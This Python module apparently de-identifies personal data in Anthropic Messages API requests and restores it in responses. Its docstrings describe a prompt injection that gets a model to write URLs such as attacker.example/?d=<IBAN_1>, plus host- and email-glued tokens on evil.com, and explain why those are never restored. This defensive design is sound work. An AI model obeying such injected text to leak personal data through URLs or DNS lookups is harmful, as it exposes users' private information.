"""Reversible, stateless pseudonymization of Anthropic Messages API requests.

The Messages API is stateless: every request carries the whole conversation. veilgate uses
that to stay stateless too. The value -> token table is rebuilt from scratch on each request,
assigning tokens in order of first appearance. Because conversation history is append-only,
a value keeps the same token on every turn, which keeps upstream prompt caching effective.
No value is written to disk or kept after the request.
"""

from __future__ import annotations

import json
import re
from collections import Counter
from collections.abc import Callable
from dataclasses import dataclass, field
from typing import Any

from . import fuzzy
from .detect import Detector

TOKEN_LABEL = {
    "PERSON": "PERSON",
    "EMAIL_ADDRESS": "EMAIL",
    "PHONE_NUMBER": "PHONE",
    "IBAN_CODE": "IBAN",
    "CREDIT_CARD": "CARD",
    "IP_ADDRESS": "IP",
    "FR_NIR": "NIR",
    "FR_SIRET": "SIRET",
    "FR_ADDRESS": "ADDRESS",
    "LOCATION": "LOCATION",
    "ORGANIZATION": "ORG",
    "CUSTOM": "PRIVATE",
}

NUMBER_LIKE = frozenset({"PHONE_NUMBER", "IBAN_CODE", "CREDIT_CARD", "FR_NIR", "FR_SIRET"})
"""Values written with free separators: "06 12 34 56 78", "06.12.34.56.78", "0612345678"
are one number and get one token."""

_LABELS = "|".join(sorted(set(TOKEN_LABEL.values()), key=len, reverse=True))
TOKEN_RE = re.compile(rf"<(?i:(?P<label>{_LABELS}))_(?P<number>\d{{1,4}})(?!\d)>?")
"""A token as the model writes it back: `<PERSON_1>`, or `<Person_1>` when it changes the
case. Only the bracketed form is restored: bare `PERSON_1` or `IP_1` in generated code is
an identifier, not a token."""

URL_RE = re.compile(
    rf"(?:https?://|ftp://|www\.)(?:[^\s\"'()\[\]{{}}<>`]|<(?i:{_LABELS})_\d{{1,4}}>?)+",
    re.IGNORECASE,
)
"""Tokens inside a URL are never restored. A prompt injection in a tool result could ask
the model for `https://attacker.example/?d=<IBAN_1>`; restoring it would hand the real
IBAN to whoever renders or fetches that URL."""

HOST_AFTER = re.compile(r"\.[A-Za-z0-9-]{2,}|@[A-Za-z0-9-]")
HOST_BEFORE = re.compile(r"(?:[A-Za-z0-9-]\.|@)$")
"""A label glued to a host name or an email address (`<PERSON_1>.attacker.example`,
`x.<PERSON_1>.evil.com`, `<PERSON_1>@evil.com`) is never restored: a DNS lookup or a mail
sent there would carry the real value out. A sentence ending after a label
(`Bonjour <PERSON_1>.`) is not glued to anything."""

_NOT_ALNUM_BEFORE = r"(?<![^\W_])"  # start of string, or a char that is not a letter/digit
_NOT_ALNUM_AFTER = r"(?![^\W_])"


def canonical(label: str, number: str) -> str:
    return f"<{label.upper()}_{int(number)}>"


def _digits_key(value: str) -> str:
    return re.sub(r"[\W_]", "", value).upper()


def _text_key(value: str) -> str:
    return fuzzy.key(value)


def _value_pattern(value: str, entity: str) -> str:
    """A pattern matching `value` written with other separators or another case."""
    if entity in NUMBER_LIKE:
        chars = re.sub(r"[\W_]", "", value)
        # A leading "+" belongs to the number: left outside, "+<PHONE_1>" would restore
        # as "++33…".
        return r"\+?" + r"[\s.\-]?".join(re.escape(c) for c in chars)
    return fuzzy.pattern(value)


@dataclass
class Mapping:
    to_token: dict[str, str] = field(default_factory=dict)
    to_value: dict[str, str] = field(default_factory=dict)
    counts: Counter[str] = field(default_factory=Counter)
    reserved: set[str] = field(default_factory=set)
    """Tokens already present in the incoming text (a pasted earlier answer, say). They
    are never assigned, so restoring them cannot substitute a different person."""
    events: list[tuple[str, ...]] = field(default_factory=list)
    """Every distinct `add` and every reservation, in order, with the label it produced.
    Replaying them through a fresh Mapping rebuilds this one exactly (the journal)."""
    _seen: set[tuple[str, str]] = field(default_factory=set)
    _by_digits: dict[str, str] = field(default_factory=dict)
    _by_text: dict[str, str] = field(default_factory=dict)
    _patterns: dict[str, str] = field(default_factory=dict)
    _compiled: re.Pattern[str] | None = None

    def _lookup(self, value: str, entity: str | None = None) -> str | None:
        if entity is None or entity in NUMBER_LIKE:
            token = self._by_digits.get(_digits_key(value))
            if token or entity is not None:
                return token
        return self._by_text.get(_text_key(value))

    def add(self, value: str, entity: str) -> str:
        token = self._lookup(value, entity)
        if token is None:
            label = TOKEN_LABEL.get(entity, entity)
            self.counts[label] += 1
            while f"<{label}_{self.counts[label]}>" in self.reserved:
                self.counts[label] += 1
            token = f"<{label}_{self.counts[label]}>"
            self.to_value[token] = value
            if entity in NUMBER_LIKE:
                self._by_digits[_digits_key(value)] = token
            else:
                self._by_text[_text_key(value)] = token
        self.to_token.setdefault(value, token)
        self._patterns.setdefault(value, _value_pattern(value, entity))
        if entity == "PERSON":
            self._add_surname(value, token)
        self._compiled = None
        if (value, entity) not in self._seen:
            self._seen.add((value, entity))
            self.events.append(("add", value, entity, token))
        return token

    def reserve(self, token: str) -> None:
        """Never hand out `token`: it is already in the text and means someone else."""
        if token not in self.reserved:
            self.reserved.add(token)
            self.events.append(("reserve", token))

    def _add_surname(self, value: str, token: str) -> None:
        """Make the surname alone a variant of a known full name, so that it is masked
        where detection cannot see it ("contrat-dupuis.txt", "le dossier Dupuis").
        Skipped when the last word is also a first name: "Fatima" alone may be someone
        else, and sharing a token would restore the wrong person."""
        from .detect import first_names

        words = [w.strip(".,;:'’()") for w in value.split()]
        if len(words) < 2:
            return
        last = words[-1]
        if len(last) < 4 or not last[:1].isalpha() or last.casefold() in first_names():
            return
        key = _text_key(last)
        if key in self._by_text:
            return
        self._by_text[key] = token
        self._patterns.setdefault(last, _value_pattern(last, "PERSON"))

    def _pattern(self) -> re.Pattern[str] | None:
        """One pattern matching every known value, longest first."""
        if not self._patterns:
            return None
        if self._compiled is None:
            alts = sorted(self._patterns.values(), key=len, reverse=True)
            self._compiled = re.compile(
                _NOT_ALNUM_BEFORE + "(?:" + "|".join(alts) + ")" + _NOT_ALNUM_AFTER,
                re.IGNORECASE,
            )
        return self._compiled

    def add_spans(self, text: str, spans) -> None:
        """Add detected spans, skipping those inside an occurrence of a known value:
        "GIRARD" detected alone inside "PAUL GIRARD" must not become a second person."""
        pattern = self._pattern()
        covered = [(m.start(), m.end()) for m in pattern.finditer(text)] if pattern else []
        for s in spans:
            if any(a <= s.start and s.end <= b for a, b in covered):
                continue
            self.add(text[s.start : s.end], s.entity)

    def mask(self, text: str) -> str:
        """Replace every occurrence of every known value, in any case and with any
        separators, even where detection missed it."""
        pattern = self._pattern()
        if pattern is None or not text:
            return text

        def sub(m: re.Match[str]) -> str:
            return self._lookup(m.group(0)) or m.group(0)

        return pattern.sub(sub, text)

    def mask_aligned(self, text: str) -> tuple[str, list[tuple[int, int, int, int]]]:
        """Like `mask`, plus each replacement as (masked_start, masked_end, start, end), so
        a position in the masked text can be mapped back to the original."""
        pattern = self._pattern()
        if pattern is None or not text:
            return text, []
        out: list[str] = []
        segments: list[tuple[int, int, int, int]] = []
        last = pos = 0
        for m in pattern.finditer(text):
            token = self._lookup(m.group(0))
            if token is None:
                continue
            out.append(text[last : m.start()])
            pos += m.start() - last
            segments.append((pos, pos + len(token), m.start(), m.end()))
            out.append(token)
            pos += len(token)
            last = m.end()
        out.append(text[last:])
        return "".join(out), segments

    def restore(
        self, text: str, escape: Callable[[str], str] | None = None, before: str = ""
    ) -> str:
        """Put real values back. `before` is the text that came just before `text` in a
        stream, so that a label glued to it (`x.<PERSON_1>`) is judged in context."""
        if not self.to_value or not text:
            return text
        whole, shift = before + text, len(before)
        protected = [(m.start(), m.end()) for m in URL_RE.finditer(whole)]

        def sub(m: re.Match[str]) -> str:
            start = m.start() + shift
            if any(a <= start < b for a, b in protected):
                return m.group(0)
            if HOST_AFTER.match(text, m.end()) or HOST_BEFORE.search(whole[:start]):
                return m.group(0)
            value = self.to_value.get(canonical(m["label"], m["number"]))
            if value is None:
                return m.group(0)
            return escape(value) if escape else value

        return TOKEN_RE.sub(sub, text)

    def summary(self) -> dict[str, int]:
        return dict(self.counts)


def to_original(position: int, segments: list[tuple[int, int, int, int]]) -> int | None:
    """Map a position in masked text to the original text, or None inside a token."""
    shift = 0
    for m_start, m_end, start, end in segments:
        if position < m_start:
            break
        if position < m_end:
            return start if position == m_start else None
        shift = end - m_end
    return position + shift


def json_escape(value: str) -> str:
    """Escape a value for insertion inside an already-open JSON string."""
    return json.dumps(value, ensure_ascii=False)[1:-1]


Slot = tuple[Any, Any]  # (container, key) of a string to rewrite in place


def mask_slots(slots: list[Slot], detector: Detector) -> Mapping:
    """Rewrite every slot in place, replacing personal data with labels. Labels already in
    the text are reserved first, so they are never handed to someone else."""
    mapping = Mapping()
    for holder, key in slots:
        for m in TOKEN_RE.finditer(holder[key]):
            mapping.reserve(canonical(m["label"], m["number"]))
    for holder, key in slots:
        text = holder[key]
        mapping.add_spans(text, detector.detect(text))
    for holder, key in slots:
        holder[key] = mapping.mask(holder[key])
    return mapping


def pseudonymize_request(body: dict[str, Any], detector: Detector) -> Mapping:
    """Rewrite an Anthropic Messages request in place. Returns the mapping."""
    from .adapters.anthropic import request_slots as anthropic_slots

    return mask_slots(anthropic_slots(body), detector)


# --- restoring the response ----------------------------------------------------------


def restore_value(value: Any, mapping: Mapping) -> Any:
    if isinstance(value, str):
        return mapping.restore(value)
    if isinstance(value, dict):
        return {k: restore_value(v, mapping) for k, v in value.items()}
    if isinstance(value, list):
        return [restore_value(v, mapping) for v in value]
    return value


ToolPolicy = frozenset[str] | None
"""Tools whose arguments get real values back: a set of names, or None for every tool."""


def tool_allowed(policy: ToolPolicy, name: Any) -> bool:
    return policy is None or name in policy


_MOVED = {
    "KNOWN_BLOCKS",
    "KNOWN_KEYS",
    "OPAQUE_BLOCKS",
    "PARAMETER_KEYS",
    "STRUCTURAL_KEYS",
    "binary_blocks",
    "request_slots",
    "restore_response",
    "unsupported",
}


def __getattr__(name: str) -> Any:
    """Names moved to veilgate.adapters.anthropic, still importable from here for one
    release (loaded on first use, to avoid an import cycle)."""
    if name in _MOVED:
        from .adapters import anthropic

        return getattr(anthropic, name)
    raise AttributeError(name)
